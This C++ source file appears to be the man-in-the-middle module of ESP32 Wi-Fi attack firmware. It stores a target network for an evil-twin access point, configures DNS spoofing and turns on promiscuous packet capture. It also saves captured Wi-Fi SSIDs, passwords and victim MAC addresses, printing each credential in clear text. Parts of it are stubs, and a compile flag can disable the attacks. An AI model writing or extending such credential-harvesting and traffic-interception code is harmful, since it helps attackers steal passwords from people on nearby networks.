#include "mitm.h"
#include "config.h"
#include <WiFi.h>
#include <DNSServer.h>
#include <esp_wifi.h>
#include "webserver.h"

// MITM State
static bool mitmActive = false;
static bool monitoringActive = false;
static String targetSSID = "";
static String targetBSSID = "";
static int targetChannel = 1;
static uint32_t credentialsCaptured = 0;

// Packet statistics
static uint32_t httpPackets = 0;
static uint32_t httpsPackets = 0;
static uint32_t dnsPackets = 0;

// DNS Spoofing
static bool dnsSpoofEnabled = false;
static String spoofDomain = "";
static String spoofIP = "";

// Captured credentials storage
#define MAX_CREDENTIALS 50
struct Credential {
  String ssid;
  String password;
  String mac;
  unsigned long timestamp;
};
static Credential credentials[MAX_CREDENTIALS];
static int credentialIndex = 0;

void mitm_init() {
  mitmActive = false;
  monitoringActive = false;
  credentialsCaptured = 0;
  httpPackets = 0;
  httpsPackets = 0;
  dnsPackets = 0;
}

void mitm_startAttack(const String& ssid, const String& bssid, int channel) {
#if DISABLE_ATTACKS
  Serial.println("MITM attack attempted but DISABLE_ATTACKS is set.");
  return;
#else
  targetSSID = ssid;
  targetBSSID = bssid;
  targetChannel = channel;
  mitmActive = true;
  
  Serial.println("=== MITM Attack Started ===");
  Serial.printf("Target: %s (%s) on CH%d\n", ssid.c_str(), bssid.c_str(), channel);
  Serial.println("Evil Twin AP will capture credentials");
  
  // Note: Actual evil twin setup happens in attack mode
  // This just stores the configuration
#endif
}

void mitm_stopAttack() {
  mitmActive = false;
  monitoringActive = false;
  Serial.println("MITM attack stopped");
  Serial.printf("Total credentials captured: %d\n", credentialsCaptured);
}

bool mitm_isActive() {
  return mitmActive;
}

uint32_t mitm_getCapturedCredentials() {
  return credentialsCaptured;
}

String mitm_getMonitoringData() {
  String data = "=== Packet Monitoring ===\n";
  data += "HTTP: " + String(httpPackets) + "\n";
  data += "HTTPS: " + String(httpsPackets) + "\n";
  data += "DNS: " + String(dnsPackets) + "\n";
  data += "Credentials: " + String(credentialsCaptured) + "\n";
  return data;
}

void mitm_enableDNSSpoofing(const String& targetDomain, const String& spoofToIP) {
#if DISABLE_ATTACKS
  return;
#else
  dnsSpoofEnabled = true;
  spoofDomain = targetDomain;
  spoofIP = spoofToIP;
  Serial.printf("DNS Spoofing: %s -> %s\n", targetDomain.c_str(), spoofToIP.c_str());
#endif
}

void mitm_disableDNSSpoofing() {
  dnsSpoofEnabled = false;
  Serial.println("DNS Spoofing disabled");
}

void mitm_startMonitoring() {
#if DISABLE_ATTACKS
  return;
#else
  monitoringActive = true;
  httpPackets = 0;
  httpsPackets = 0;
  dnsPackets = 0;
  Serial.println("Packet monitoring started");
  
  // Enable promiscuous mode for packet capture
  // Note: This only works when NOT in AP mode
  esp_wifi_set_promiscuous(true);
#endif
}

void mitm_stopMonitoring() {
  monitoringActive = false;
  esp_wifi_set_promiscuous(false);
  Serial.println("Packet monitoring stopped");
}

void mitm_getPacketStats(uint32_t& httpCount, uint32_t& httpsCount, uint32_t& dnsCount) {
  httpCount = httpPackets;
  httpsCount = httpsPackets;
  dnsCount = dnsPackets;
}

// Helper function to save captured credentials
void mitm_saveCredential(const String& ssid, const String& password, const String& mac) {
  if (credentialIndex < MAX_CREDENTIALS) {
    credentials[credentialIndex].ssid = ssid;
    credentials[credentialIndex].password = password;
    credentials[credentialIndex].mac = mac;
    credentials[credentialIndex].timestamp = millis();
    credentialIndex++;
    credentialsCaptured++;
    
    Serial.println("=== CREDENTIAL CAPTURED ===");
    Serial.printf("SSID: %s\n", ssid.c_str());
    Serial.printf("Password: %s\n", password.c_str());
    Serial.printf("MAC: %s\n", mac.c_str());
    Serial.println("===========================");
  }
}
